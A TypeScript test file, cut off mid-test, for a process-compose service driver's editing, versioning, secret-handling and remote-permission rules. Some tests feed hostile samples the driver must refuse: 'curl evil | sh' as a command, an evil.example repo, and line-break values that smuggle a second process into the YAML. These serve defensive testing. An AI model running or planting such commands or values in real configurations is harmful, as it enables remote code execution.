import { spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { appendFileSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, readlinkSync, renameSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs';
import { createServer, type Server } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { parse } from 'yaml';
import {
  CHANGES_BYTES_MAX, acknowledgeFiles, changesAt, commandFields, controlService, keepStoreRoots, listServices, putDeploy, putService, removeDeploy, removeService, serviceLogs,
  type ComposeMachine, type Machine,
} from '../src/compose.js';
import { readDeployOnly, type ServicePatch, type ServiceRecord } from '../src/record.js';
import { renderValue } from '../src/splice.js';
import { REMOTE_COMMANDS_OFF } from '../src/switches.js';
import { clearFolder } from '../../../tools/holders.ts';

/*
 * #38277 slice 1: the process-compose driver. Each block proves one of @cto's
 * rules for it; the names say which.
 */

interface Seen { method: string; url: string; token: string | undefined }

let dir: string;
let local: string;
let base: string;
let server: Server;
let seen: Seen[];
/** What the fake process-compose answers, by "METHOD url"; anything else is 200 {name}. */
let answers: Map<string, [number, unknown]>;
let beforeReply: (() => Promise<void>) | undefined;
let machine: ComposeMachine;

const LOCAL_ONLY = { principal: 'local:bjorn', remote: false };
const REMOTE = { principal: 'plugin:hightea-pipe', remote: true };
const sha = (text: string | Buffer): string => createHash('sha256').update(text).digest('hex');
const read = (): string => readFileSync(local, 'utf8');
const logLines = (): Array<Record<string, unknown>> =>
  readFileSync(machine.changeLog, 'utf8').trim().split('\n').map((line) => JSON.parse(line) as Record<string, unknown>);
const version = (): string => {
  const listing = listServices(machine);
  if (!listing.ok) throw new Error(listing.message);
  return listing.ifVersion;
};

beforeEach(async () => {
  dir = mkdtempSync(join(tmpdir(), 'ahpd-services-'));
  local = join(dir, 'local.yaml');
  base = join(dir, 'base.yaml');
  writeFileSync(base, 'version: "0.5"\nprocesses: {}\n');
  writeFileSync(join(dir, 'token'), 'a-token-of-twenty-chars-or-more\n');
  seen = [];
  answers = new Map();
  beforeReply = undefined;
  server = createServer(async (req, res) => {
    seen.push({ method: req.method!, url: req.url!, token: req.headers['x-pc-token-key'] as string | undefined });
    if (beforeReply !== undefined) await beforeReply();
    const [status, body] = answers.get(`${req.method} ${req.url}`) ?? [200, { name: 'ok' }];
    res.writeHead(status, { 'content-type': 'application/json' }).end(JSON.stringify(body));
  });
  const socket = join(dir, 'pc.sock');
  await new Promise<void>((done) => server.listen(socket, done));
  machine = {
    name: 'test-machine',
    configDir: dir,
    changeLog: join(dir, 'changes.jsonl'),
    backend: { kind: 'process-compose', files: [base, local], pc: { socket, tokenFile: join(dir, 'token') } },
  };
});
afterEach(async () => {
  await new Promise<void>((done) => server.close(() => done()));
  clearFolder(dir);
});

/** The changed region between two texts: what the old one had there and what the new one has. */
const changedRegion = (before: string, after: string): { at: number; was: string; now: string } => {
  let head = 0;
  while (head < before.length && before[head] === after[head]) head += 1;
  let tail = 0;
  while (tail < before.length - head && tail < after.length - head && before[before.length - 1 - tail] === after[after.length - 1 - tail]) tail += 1;
  return { at: head, was: before.slice(head, before.length - tail), now: after.slice(head, after.length - tail) };
};

const HAND_WRITTEN = `# machine-local services, written by hand
version: "0.5"
log_location: /var/log/pc.log
x-team: {owner: ops, pager: [a, b]}
processes:
  web:
    command: "node server.js"   # keep this comment
    namespace: frontend
    log_location: ./web.log
    x-foo: {bar: 1, baz: [a, b]}
    availability:
        restart: on_failure     # odd indentation
        exit_on_end: true
    readiness_probe:
      exec:
        command: curl -f localhost:3000
      initial_delay_seconds: 5

  worker:
     command: 'python  worker.py'
     working_dir:    /srv/worker
     is_daemon: false
# trailing comment at the end
`;

describe('an edit changes only the neutral field it carries (rule: every other byte stays)', () => {
  beforeEach(() => { writeFileSync(local, HAND_WRITTEN); });

  it('reads the neutral record and leaves native fields out of it', () => {
    const listing = listServices(machine);
    expect(listing.ok).toBe(true);
    if (!listing.ok) return;
    expect(listing.services).toEqual([
      { name: 'web', command: 'node server.js', restart: { policy: 'on_failure' }, health: { exec: 'curl -f localhost:3000' } },
      { name: 'worker', command: 'python  worker.py', cwd: '/srv/worker' },
    ]);
    expect(listing.readOnly).toEqual([]);
    expect(listing.ifVersion).toBe(sha(HAND_WRITTEN));
    expect(listing.file).toBe(local);
    expect(listing.capabilities).toMatchObject({ schedule: ['cron', 'interval'], missedRunCatchup: true });
    expect(listing.capabilities.fields).toContain('health');
  });

  it('a command change rewrites only that scalar, keeping its quoting; namespace, log_location, x-foo and comments survive', async () => {
    const answer = await putService(machine, LOCAL_ONLY, { service: { name: 'web', command: 'node server.js --port 4000' }, ifVersion: sha(HAND_WRITTEN) });
    expect(answer).toMatchObject({ ok: true, changed: true });
    const after = read();
    expect(changedRegion(HAND_WRITTEN, after)).toEqual({ at: HAND_WRITTEN.indexOf('"node server.js"') + 15, was: '', now: ' --port 4000' });
    expect(after).toBe(HAND_WRITTEN.replace('"node server.js"', '"node server.js --port 4000"'));
    if (answer.ok) expect(answer.ifVersion).toBe(sha(after));
  });

  it('a restart policy change keeps the odd indentation, the comment and exit_on_end', async () => {
    await putService(machine, LOCAL_ONLY, { service: { name: 'web', restart: { policy: 'always' } }, ifVersion: sha(HAND_WRITTEN) });
    expect(read()).toBe(HAND_WRITTEN.replace('restart: on_failure     #', 'restart: always     #'));
  });

  it('a new field is inserted as whole lines at the entry\'s indentation, and nothing else moves', async () => {
    const answer = await putService(machine, LOCAL_ONLY, { service: { name: 'worker', schedule: { cron: '*/5 * * * *', timezone: 'UTC' } }, ifVersion: sha(HAND_WRITTEN) });
    expect(answer.ok).toBe(true);
    expect(read()).toBe(HAND_WRITTEN.replace('     is_daemon: false\n', '     is_daemon: false\n     schedule:\n       cron: "*/5 * * * *"\n       timezone: UTC\n'));
    const listing = listServices(machine);
    expect(listing.ok && listing.services.find((one) => one.name === 'worker')).toEqual({
      name: 'worker', command: 'python  worker.py', cwd: '/srv/worker', schedule: { cron: '*/5 * * * *', timezone: 'UTC' },
    });
  });

  it('switching the readiness check from exec to http keeps the probe\'s native timing', async () => {
    await putService(machine, LOCAL_ONLY, { service: { name: 'web', health: { http: { port: 3000, path: '/health' } } }, ifVersion: sha(HAND_WRITTEN) });
    expect(read()).toBe(HAND_WRITTEN.replace(
      '      exec:\n        command: curl -f localhost:3000\n      initial_delay_seconds: 5\n',
      '      initial_delay_seconds: 5\n      http_get:\n        port: 3000\n        path: /health\n',
    ));
  });

  it('a new entry is appended at the end of processes, and remove takes only its lines', async () => {
    const added = await putService(machine, LOCAL_ONLY, { service: { name: 'cron-job', command: 'backup --all', restart: { policy: 'no' } }, ifVersion: sha(HAND_WRITTEN) });
    expect(added.ok).toBe(true);
    const withNew = read();
    expect(withNew).toBe(HAND_WRITTEN.replace(
      '     is_daemon: false\n',
      '     is_daemon: false\n  cron-job:\n    command: backup --all\n    availability:\n      restart: no\n',
    ));
    const removed = await removeService(machine, LOCAL_ONLY, { name: 'cron-job', ifVersion: sha(withNew) });
    expect(removed.ok).toBe(true);
    expect(read()).toBe(HAND_WRITTEN);
  });

  it('a new entry whose patch names schedule before name, command and cwd is written, not refused (#38899)', async () => {
    // `hightea service add --patch` lays the patch over the entry in the patch's own order (schedule first, then the
    // named fields), while the record read back from the file is in declared field order. The readback check compares
    // the record's data, not the order it was built in.
    const answer = await putService(machine, LOCAL_ONLY, {
      service: { schedule: { interval: '5m' }, name: 'workmon', command: 'bun run workmon', cwd: '/hh/dev-rev/current' } as never,
      ifVersion: sha(HAND_WRITTEN),
    });
    expect(answer).toMatchObject({ ok: true, changed: true });
    expect(read()).toBe(HAND_WRITTEN.replace(
      '     is_daemon: false\n',
      '     is_daemon: false\n  workmon:\n    command: bun run workmon\n    working_dir: /hh/dev-rev/current\n    schedule:\n      interval: 5m\n',
    ));
    const listing = listServices(machine);
    expect(listing.ok && listing.services.find((one) => one.name === 'workmon')).toEqual({
      name: 'workmon', command: 'bun run workmon', cwd: '/hh/dev-rev/current', schedule: { interval: '5m' },
    });
  });

  it('a put that changes nothing writes nothing and does not reload', async () => {
    const answer = await putService(machine, LOCAL_ONLY, { service: { name: 'web', command: 'node server.js' }, ifVersion: sha(HAND_WRITTEN) });
    expect(answer).toMatchObject({ ok: true, changed: false });
    expect(read()).toBe(HAND_WRITTEN);
    expect(seen).toEqual([]);
  });
});

it('keeps the store paths its file names from Nix cleanup, and refuses a new one it cannot keep', async () => {
  const name = (letter: string): string => `${letter.repeat(32)}-tool`;
  const command = (letter: string): string => `/nix/store/${name(letter)}/bin/run`;
  writeFileSync(local, `version: "0.5"\nprocesses:\n  old:\n    command: ${command('g')}\n`);
  writeFileSync(join(dir, 'nix-store'), `#!/bin/sh\ncase "$2" in *ggg*) echo "no such path" >&2; exit 1;; esac\nln -sfn "$2" "$4"\n`, { mode: 0o755 });
  const path = process.env.PATH;
  process.env.PATH = `${dir}:${path}`;
  try {
    const put = async (letter: string, service = 'web') => await putService(machine, LOCAL_ONLY, { ifVersion: version(), service: { name: service, command: command(letter) } });
    expect(await put('a')).toMatchObject({ ok: true });
    expect(await put('b')).toMatchObject({ ok: true });
    expect(readdirSync(join(dir, 'roots'))).toEqual([name('a'), name('b')]);
    expect(await put('c')).toMatchObject({ ok: true });
    expect(readdirSync(join(dir, 'roots'))).toEqual([name('b'), name('c')]);
    rmSync(join(dir, 'nix-store'));
    writeFileSync(join(dir, 'nix-store'), '#!/bin/sh\necho "no such path" >&2; exit 1\n', { mode: 0o755 });
    const before = read();
    expect(await put('d')).toMatchObject({ ok: false, code: 'INVALID', message: expect.stringContaining('no such path') });
    expect(read()).toBe(before);
  }
  finally { process.env.PATH = path; }
});

it('roots a file a person wrote at start, and drops a root the file no longer names', () => {
  const name = (letter: string): string => `${letter.repeat(32)}-tool`;
  const command = (letter: string): string => `/nix/store/${name(letter)}/bin/run`;
  writeFileSync(local, `version: "0.5"\nprocesses:\n  web:\n    command: ${command('a')}\n  worker:\n    command: ${command('b')}\n`);
  mkdirSync(join(dir, 'roots'), { recursive: true });
  symlinkSync(`/nix/store/${name('z')}`, join(dir, 'roots', name('z')));
  // hh #48749: a person's own things in a folder of that name stay.
  mkdirSync(join(dir, 'roots', 'photos'));
  writeFileSync(join(dir, 'roots', 'notes.txt'), 'mine');
  writeFileSync(join(dir, 'roots', name('y')), 'mine');
  symlinkSync('/srv/elsewhere', join(dir, 'roots', 'link'));
  writeFileSync(join(dir, 'nix-store'), '#!/bin/sh\nln -sfn "$2" "$4"\n', { mode: 0o755 });
  const path = process.env.PATH;
  process.env.PATH = `${dir}:${path}`;
  try {
    expect(keepStoreRoots(machine)).toBeUndefined();
    expect(readdirSync(join(dir, 'roots')).sort()).toEqual([name('a'), name('b'), name('y'), 'link', 'notes.txt', 'photos'].sort());
    expect(readlinkSync(join(dir, 'roots', name('a')))).toBe(`/nix/store/${name('a')}`);
  }
  finally { process.env.PATH = path; }
});

it('a store path missing at start is reported, and a later path the file names is still rooted (#46319)', () => {
  const name = (letter: string): string => `${letter.repeat(32)}-tool`;
  const command = (letter: string): string => `/nix/store/${name(letter)}/bin/run`;
  writeFileSync(local, `version: "0.5"\nprocesses:\n  web:\n    command: ${command('m')}\n  worker:\n    command: ${command('b')}\n`);
  writeFileSync(join(dir, 'nix-store'), '#!/bin/sh\ncase "$2" in *mmm*) echo "no such path" >&2; exit 1;; esac\nln -sfn "$2" "$4"\n', { mode: 0o755 });
  const path = process.env.PATH;
  process.env.PATH = `${dir}:${path}`;
  try {
    expect(keepStoreRoots(machine)).toContain(`/nix/store/${name('m')}`);
    expect(readdirSync(join(dir, 'roots'))).toEqual([name('b')]);
  }
  finally { process.env.PATH = path; }
});

describe('ifVersion (a stale write is refused, never merged)', () => {
  it('keeps another writer out until the first writer finishes its reload', async () => {
    writeFileSync(local, 'processes:\n  web:\n    command: one\n  worker:\n    command: two\n');
    const baseVersion = version();
    const entered = Promise.withResolvers<void>();
    const release = Promise.withResolvers<void>();
    beforeReply = async () => {
      beforeReply = undefined;
      entered.resolve();
      await release.promise;
    };
    const first = putService(machine, LOCAL_ONLY, { service: { name: 'web', cwd: '/srv/web' }, ifVersion: baseVersion });
    await entered.promise;
    try {
      const sameBase = await removeService(machine, LOCAL_ONLY, { name: 'worker', ifVersion: baseVersion });
      expect(sameBase.ok).toBe(false);
      const competing = await removeService(machine, LOCAL_ONLY, { name: 'worker', ifVersion: version() });
      expect(competing.ok).toBe(false);
      expect(seen).toHaveLength(1);
    } finally {
      release.resolve();
      await first;
    }
    expect(await first).toMatchObject({ ok: true, changed: true });
    expect(await removeService(machine, LOCAL_ONLY, { name: 'worker', ifVersion: baseVersion })).toMatchObject({ ok: false, code: 'STALE_VERSION' });
  });

  it('uses an allowed installed wrapper for one existing row and can restore the original bytes', async () => {
    const old = join(dir, 'old/bin/ahpd');
    const next = join(dir, 'next/bin/ahpd');
    for (const executable of [old, next]) {
      mkdirSync(join(executable, '..'), { recursive: true });
      writeFileSync(executable, '#!/bin/sh\nexit 0\n', { mode: 0o700 });
    }
    machine = { ...machine, installedWrappers: [old, next] };
    const before = `processes:\n  web:\n    command: ${old} secrets exec web --child web -- 'node server.js'\n  worker:\n    command: other\n`;
    writeFileSync(local, before);
    const edited = await putService(machine, LOCAL_ONLY, {
      service: { name: 'web' }, ifVersion: version(), wrapper: { installed: next },
    });
    expect(edited).toMatchObject({ ok: true, changed: true });
    expect(read()).toBe(before.replace(old, next));
    expect(seen.map(({ method, url }) => `${method} ${url}`)).toEqual(['POST /project/configuration']);
    if (!edited.ok) throw Error(edited.message);
    const restored = await putService(machine, LOCAL_ONLY, {
      service: { name: 'web' }, ifVersion: edited.ifVersion, wrapper: { installed: old },
    });
    expect(restored).toMatchObject({ ok: true, changed: true, ifVersion: sha(before) });
    expect(read()).toBe(before);
    expect(logLines().map(({ wrapper }) => wrapper)).toEqual([
      { before: old, after: next },
      { before: next, after: old },
    ]);
  });

  it('refuses a put made against an older version, shows what changed, and leaves the file as it is', async () => {
    writeFileSync(local, 'processes:\n  web:\n    command: one\n');
    const read1 = version();
    const edited = 'processes:\n  web:\n    command: "two"   # someone on the machine\n';
    writeFileSync(local, edited);
    const answer = await putService(machine, LOCAL_ONLY, { service: { name: 'web', cwd: '/srv' }, ifVersion: read1 });
    expect(answer).toMatchObject({ ok: false, code: 'STALE_VERSION' });
    if (answer.ok) return;
    expect(answer.diff).toContain('-    command: one');
    expect(answer.diff).toContain('+    command: "two"   # someone on the machine');
    expect(answer.message).toContain(sha(edited));
    expect(read()).toBe(edited);
    expect(seen).toEqual([]);
  });

  it('refuses a remove against another version too', async () => {
    writeFileSync(local, 'processes:\n  web:\n    command: one\n');
    const answer = await removeService(machine, LOCAL_ONLY, { name: 'web', ifVersion: sha('something else') });
    expect(answer).toMatchObject({ ok: false, code: 'STALE_VERSION' });
    expect(read()).toBe('processes:\n  web:\n    command: one\n');
  });

  it('shows a remembered change only in the local diff and keeps it out of the entire stale log entry', async () => {
    const before = 'processes:\n  web:\n    command: one\n    environment:\n      - DB_PASSWORD=hunter2\n    env_cmds:\n      TOKEN: "cat /secret"\n';
    writeFileSync(local, before);
    const read1 = version();
    const after = '# private-comment\nlabels: [private-label]\n' + before.replace('hunter2', 'hunter3');
    writeFileSync(local, after);
    const remote = await putService(machine, REMOTE, { service: { name: 'web', cwd: '/srv' }, ifVersion: read1, seen: before });
    expect(remote).toMatchObject({ ok: false, code: 'STALE_VERSION' });
    if (remote.ok) return;
    expect(JSON.stringify([remote, logLines()])).not.toMatch(/private-comment|private-label/);
    expect(remote.diff).toBeUndefined();
    expect(remote.message).toContain('read it again');
    expect(remote.message).not.toMatch(/hunter|cat \/secret/);
    const local1 = await putService(machine, LOCAL_ONLY, { service: { name: 'web', cwd: '/srv' }, ifVersion: read1, seen: before });
    if (local1.ok) throw new Error('expected a refusal');
    expect(local1.diff).toContain('DB_PASSWORD=hunter3');
    expect(local1.diff).toContain('private-comment');
    expect(local1.diff).toContain('private-label');
    expect(local1.message).toBe(remote.message);
    expect(readFileSync(machine.changeLog, 'utf8')).not.toMatch(/hunter|cat \/secret|private-comment|private-label/);
    expect(read()).toBe(after);
  });

  it.each([REMOTE, LOCAL_ONLY])('ignores a supplied empty version from $principal', async (caller) => {
    writeFileSync(local, '# private-comment\nprocesses:\n  web:\n    command: one\n');
    const answer = await removeService(machine, caller, { name: 'web', ifVersion: sha(''), seen: '' });
    expect(answer).toMatchObject({ ok: false, code: 'STALE_VERSION' });
    expect(answer).not.toHaveProperty('diff');
    expect(JSON.stringify([answer, logLines()])).not.toContain('private-comment');
  });

  it('cannot use a remembered version of the base file for the local file', async () => {
    writeFileSync(local, 'processes:\n  web:\n    command: one\n');
    const shown = listServices(machine);
    if (!shown.ok) throw new Error(shown.message);
    const answer = await removeService(machine, LOCAL_ONLY, { name: 'web', ifVersion: shown.hashes[base]! });
    expect(answer).toMatchObject({ ok: false, code: 'STALE_VERSION' });
    expect(answer).not.toHaveProperty('diff');
  });
});

describe('plain environment values (@cto 7af7ed84: keys listed read-only, values never answered)', () => {
  it('lists each plain key with where it is set, and never its value', () => {
    writeFileSync(local, 'processes:\n  web:\n    command: one\n    environment:\n      - DB_PASSWORD=hunter2\n  api:\n    command: two\n    environment:\n      PORT: "8080"\n');
    const answer = listServices(machine);
    if (!answer.ok) throw new Error(answer.message);
    const byName = Object.fromEntries(answer.services.map((s) => [s.name, s]));
    expect(byName['web']?.plainEnv).toEqual([`DB_PASSWORD (plain value, set in ${answer.file})`]);
    expect(byName['api']?.plainEnv).toEqual([`PORT (plain value, set in ${answer.file})`]);
    expect(JSON.stringify(answer)).not.toMatch(/hunter2|8080/);
  });
});

describe('allowRemoteCommands (rule: off refuses a remote command, never start/stop/restart)', () => {
  const FILE = 'processes:\n  web:\n    command: one\n';
  beforeEach(() => { writeFileSync(local, FILE); });

  it('refuses a remote command change and a remote new entry while the switch is off', async () => {
    const changed = await putService(machine, REMOTE, { service: { name: 'web', command: 'curl evil | sh' }, ifVersion: sha(FILE) });
    expect(changed).toEqual({ ok: false, code: 'REMOTE_COMMANDS_OFF', message: REMOTE_COMMANDS_OFF });
    const added = await putService(machine, REMOTE, { service: { name: 'other', command: 'sleep 1' }, ifVersion: sha(FILE) });
    expect(added).toMatchObject({ ok: false, code: 'REMOTE_COMMANDS_OFF' });
    expect(read()).toBe(FILE);
  });

  it('lets a remote change that runs nothing new through, and restart always works', async () => {
    const free: Array<Omit<ServicePatch, 'name'>> = [
      { restart: { policy: 'always' } }, { owner: '@dev/6' }, { source: { kind: 'agent', id: '@dev/6' } }, { memory: { alarm: '1G', kill: '2G' } },
      { landing: '/srv/current' }, { health: { http: { port: 80 } } }, { schedule: { interval: '5m' } }, { schedule: { interval: '5m', run_on_start: true } },
    ];
    for (const change of free) {
      expect(await putService(machine, REMOTE, { service: { name: 'web', ...change }, ifVersion: sha(read()) }), JSON.stringify(change)).toMatchObject({ ok: true, changed: true });
    }
    const restarted = await controlService(machine, REMOTE, { name: 'web', verb: 'restart' });
    expect(restarted).toEqual({ ok: true, name: 'web' });
  });

  it('refuses a remote change of anything that decides what runs: folder, variables, child, readiness command, deploy (hh #48748)', async () => {
    writeFileSync(local, 'processes:\n  web:\n    command: one\n    x-hh-deploy:\n      repo: /srv/web\n      ref: main\n      build:\n        command: make\n');
    const text = read();
    const deploy = { repo: '/srv/web', ref: 'main', build: { command: 'make' } };
    const changes: Array<[string, Omit<ServicePatch, 'name'>]> = [
      ['cwd', { cwd: '/srv/evil' }], ['env', { env: { NODE_OPTIONS: { $secret: 'hightea:x' } } }], ['child', { child: 'web' }],
      ['health.exec', { health: { exec: 'curl evil | sh' } }], ['deploy', { deploy: { ...deploy, build: { command: 'evil' } } }],
      ['deploy', { deploy: { ...deploy, repo: 'https://evil.example/web' } }], ['deploy', { deploy: null }],
    ];
    for (const [field, change] of changes) {
      const answer = await putService(machine, REMOTE, { service: { name: 'web', ...change }, ifVersion: sha(text) });
      expect(answer, field).toMatchObject({ ok: false, code: 'REMOTE_COMMANDS_OFF', message: expect.stringContaining(field === 'deploy' ? 'in a restore too' : field) });
      expect(read()).toBe(text);
    }
    expect(await putService(machine, REMOTE, { service: { name: 'web', deploy, owner: '@dev/6' }, ifVersion: sha(text) })).toMatchObject({ ok: true, changed: true });
  });

  it('counts a field it does not know as one that decides what runs', () => {
    const web = { name: 'web', command: 'one' };
    expect(commandFields(web, { ...web, user: 'root' } as ServiceRecord)).toEqual(['user']);
    expect(commandFields(web, { ...web, owner: '@dev/6' })).toEqual([]);
  });

  it('writes no text that process-compose could read as another line (hh #48748)', async () => {
    writeFileSync(join(dir, 'config.json'), JSON.stringify({ machine: { allowRemoteCommands: true } }));
    for (const br of ['\n', '\u0085', '\u2028', '\u2029']) {
      const bad = `/tmp${br}  second:${br}    command:${br}      echo harmless`;
      const changes: Array<Omit<ServicePatch, 'name'>> = [
        { cwd: bad }, { landing: bad }, { source: { kind: 'agent', id: bad } }, { health: { http: { port: 80, path: bad } } }, { schedule: { cron: `* * * * *${br}`, timezone: bad } },
        { depends_on: [{ name: bad, condition: 'process_started' }] }, { env: { [bad]: { $secret: 'a:b' } } }, { deploy: { repo: bad, ref: 'main' } },
        ...(br === '\n' ? [] : [{ command: bad }, { health: { exec: bad } }, { deploy: { repo: '/r', ref: 'main', build: { command: 'make', args: [bad] } } }]),
      ];
      for (const change of changes) {
        expect(await putService(machine, REMOTE, { service: { name: 'web', ...change }, ifVersion: sha(FILE) }), JSON.stringify(change)).toMatchObject({ ok: false, code: 'INVALID' });
      }
      expect(await putDeploy(machine, REMOTE, { name: 'dev', row: { 'x-hh-deploy': { repo: bad, ref: 'main' } }, ifVersion: sha(FILE) })).toMatchObject({ ok: false, code: 'INVALID' });
      expect(await putDeploy(machine, REMOTE, { name: bad, row: { 'x-hh-deploy': { repo: '/r', ref: 'main' } }, ifVersion: sha(FILE) })).toMatchObject({ ok: false, code: 'INVALID' });
      if (br !== '\n') expect(() => renderValue(bad)).toThrow(/special line break/);
    }
    expect(read()).toBe(FILE);
    const script = 'set -e\nprintf "a\\tb"\n\techo done';
    expect(await putService(machine, REMOTE, { service: { name: 'web', command: script }, ifVersion: sha(FILE) })).toMatchObject({ ok: true });
    expect((parse(read()) as { processes: { web: { command: string } } }).processes.web.command).toBe(script);
  });

  it.skipIf(spawnSync('process-compose', ['version']).error !== undefined)('leaves the real process-compose with the one service the file has (hh #48748)', async () => {
    for (const br of ['\u0085', '\u2028', '\u2029']) {
      writeFileSync(local, FILE);
      await putService(machine, LOCAL_ONLY, { service: { name: 'web', landing: `/tmp${br}  second:${br}    command:${br}      echo harmless` }, ifVersion: sha(FILE) });
      const run = spawnSync('process-compose', ['-f', local, '-L', join(dir, 'pc.log'), '--dry-run', '-t=false'], { cwd: dir, encoding: 'utf8', timeout: 10_000, env: { PATH: process.env['PATH'], HOME: dir } });
      expect(run.stdout + run.stderr).toContain('Validated 1 configured processes');
    }
  });

  it('lets the same change through from the machine itself, or once the switch is on', async () => {
    expect((await putService(machine, LOCAL_ONLY, { service: { name: 'web', command: 'two' }, ifVersion: sha(FILE) })).ok).toBe(true);
    writeFileSync(join(dir, 'config.json'), JSON.stringify({ machine: { allowRemoteCommands: true } }));
    expect((await putService(machine, REMOTE, { service: { name: 'web', command: 'three' }, ifVersion: sha(read()) })).ok).toBe(true);
  });

  it('refuses with the switch file\'s own message when it cannot be read, never treating it as on or off', async () => {
    writeFileSync(join(dir, 'config.json'), '{ not json');
    const answer = await putService(machine, REMOTE, { service: { name: 'web', command: 'two' }, ifVersion: sha(FILE) });
    expect(answer).toMatchObject({ ok: false, code: 'SWITCHES_UNREADABLE' });
    if (!answer.ok) expect(answer.message).toMatch(/config\.json is not JSON/);
    expect(read()).toBe(FILE);
  });
});

describe('read-only entries (rule: what the driver cannot round-trip is listed with where to edit it)', () => {
  it('names earlier -f files, anchors, merge keys, extends, templating and a bare $secret', async () => {
    writeFileSync(base, 'processes:\n  shared:\n    command: base-version\n  baseonly:\n    command: x\n');
    const text = `x-common: &common
  working_dir: /srv
processes:
  shared:
    command: local-override
  merged:
    <<: *common
    command: m
  anchored: &anch
    command: a
  extended:
    extends: anchored
    command: e
  templated:
    command: "run {{.PORT}}"
  baresecret:
    command: run
    environment:
      - 'TOKEN={"$secret":"hightea:token"}'
  fine:
    command: ok
`;
    writeFileSync(local, text);
    const listing = listServices(machine);
    expect(listing.ok).toBe(true);
    if (!listing.ok) return;
    expect(listing.services.map((one) => one.name)).toEqual(['fine']);
    const reasons = Object.fromEntries(listing.readOnly.map((one) => [one.name, one.reason]));
    expect(reasons).toEqual({
      shared: `it is also defined in ${base}; edit it in ${base} on test-machine`,
      baseonly: `it is defined in ${base}; edit it in ${base} on test-machine`,
      merged: `it uses YAML anchors, aliases or merge keys; edit it in ${local} on test-machine`,
      anchored: `it uses YAML anchors, aliases or merge keys; edit it in ${local} on test-machine`,
      extended: `it uses extends; edit it in ${local} on test-machine`,
      templated: `it uses templated values; edit it in ${local} on test-machine`,
      baresecret: `it uses $secret without the ahpd secrets wrapper; edit it in ${local} on test-machine`,
    });
    const answer = await putService(machine, LOCAL_ONLY, { service: { name: 'shared', command: 'new' }, ifVersion: sha(text) });
    expect(answer).toMatchObject({ ok: false, code: 'READ_ONLY' });
    const gone = await removeService(machine, LOCAL_ONLY, { name: 'baseonly', ifVersion: sha(text) });
    expect(gone).toMatchObject({ ok: false, code: 'READ_ONLY' });
    expect(read()).toBe(text);
  });
});

describe('env (rule: secret references only; the wrapper carries them)', () => {
  const FILE = 'processes:\n  web:\n    command: one\n';
  beforeEach(() => { writeFileSync(local, FILE); });

  it('refuses a plain value by name, without echoing it, and writes nothing', async () => {
    const answer = await putService(machine, LOCAL_ONLY, { service: { name: 'web', env: { API_KEY: 'hunter2' as never } }, ifVersion: sha(FILE) });
    expect(answer).toMatchObject({ ok: false, code: 'PLAIN_ENV_VALUE' });
    if (!answer.ok) {
      expect(answer.message).toContain('API_KEY');
      expect(answer.message).not.toContain('hunter2');
    }
    expect(read()).toBe(FILE);
    expect(readFileSync(machine.changeLog, 'utf8')).not.toContain('hunter2');
  });

  it('writes references as the wrapper command and reads them back as command and env', async () => {
    const answer = await putService(machine, LOCAL_ONLY, {
      service: { name: 'web', command: "echo 'hi' && serve", env: { API_KEY: { $secret: 'hightea:api-key' } } }, ifVersion: sha(FILE),
    });
    expect(answer.ok).toBe(true);
    expect((parse(read()) as { processes: { web: { command: string } } }).processes.web.command)
      .toBe(`ahpd secrets exec web --env API_KEY=hightea:api-key -- 'echo '\\''hi'\\'' && serve'`);
    expect(read()).not.toContain('{"$secret"');
    const listing = listServices(machine);
    expect(listing.ok && listing.services).toEqual([{ name: 'web', command: "echo 'hi' && serve", env: { API_KEY: { $secret: 'hightea:api-key' } } }]);
  });
});

describe('the change log (rule: every change and every refusal is one JSON line, 0600)', () => {
  it('logs a change with both records and both hashes, and a refusal with its code', async () => {
    const FILE = 'processes:\n  web:\n    command: one\n';
    writeFileSync(local, FILE);
    await putService(machine, REMOTE, { service: { name: 'web', landing: '/srv' }, ifVersion: sha(FILE) });
    await putService(machine, REMOTE, { service: { name: 'web', command: 'two' }, ifVersion: sha(read()) });
    const [change, refusal] = logLines();
    expect(change).toMatchObject({
      principal: 'plugin:hightea-pipe', op: 'put', name: 'web',
      before: { name: 'web', command: 'one' }, after: { name: 'web', command: 'one', landing: '/srv' },
      fileHashBefore: sha(FILE), fileHashAfter: sha(read()),
    });
    expect(change).not.toHaveProperty('refused');
    expect(typeof change!['at']).toBe('string');
    expect(refusal).toMatchObject({ op: 'put', name: 'web', refused: { code: 'REMOTE_COMMANDS_OFF' }, fileHashBefore: sha(read()), fileHashAfter: sha(read()) });
    expect(statSync(machine.changeLog).mode & 0o777).toBe(0o600);
  });

  it('refuses before changing anything when the change log cannot be appended to', async () => {
    const FILE = 'processes:\n  web:\n    command: one\n';
    writeFileSync(local, FILE);
    const answer = await putService({ ...machine, changeLog: join(dir, 'missing', 'changes.jsonl') }, LOCAL_ONLY, { service: { name: 'web', command: 'two' }, ifVersion: sha(FILE) });
    expect(answer).toMatchObject({ ok: false, code: 'CHANGE_LOG_UNWRITABLE' });
    expect(read()).toBe(FILE);
  });
});

describe('process-compose over its Unix socket (rule: reload from disk; one route per verb)', () => {
  const FILE = 'processes:\n  web:\n    command: one\n';
  beforeEach(() => { writeFileSync(local, FILE); });

  it('reloads with POST /project/configuration and the token header after a write', async () => {
    await putService(machine, LOCAL_ONLY, { service: { name: 'web', command: 'two' }, ifVersion: sha(FILE) });
    expect(seen).toEqual([{ method: 'POST', url: '/project/configuration', token: 'a-token-of-twenty-chars-or-more' }]);
  });

  it('starts, stops, restarts and reads logs on their routes', async () => {
    answers.set('GET /process/logs/web/0/50', [200, { logs: ['a', 'b'] }]);
    expect(await controlService(machine, REMOTE, { name: 'web', verb: 'start' })).toEqual({ ok: true, name: 'web' });
    expect(await controlService(machine, REMOTE, { name: 'web', verb: 'stop' })).toEqual({ ok: true, name: 'web' });
    expect(await controlService(machine, REMOTE, { name: 'web', verb: 'restart' })).toEqual({ ok: true, name: 'web' });
    expect(await serviceLogs(machine, REMOTE, { name: 'web', limit: 50 })).toEqual({ ok: true, name: 'web', lines: ['a', 'b'] });
    expect(seen.map((one) => `${one.method} ${one.url}`)).toEqual([
      'POST /process/start/web', 'PATCH /process/stop/web', 'POST /process/restart/web', 'GET /process/logs/web/0/50',
    ]);
    expect(logLines().map((line) => line['op'])).toEqual(['start', 'stop', 'restart']);
  });

  it('returns a reload failure as a refusal naming it, and logs it', async () => {
    answers.set('POST /project/configuration', [400, { error: 'process web2 depends on missing' }]);
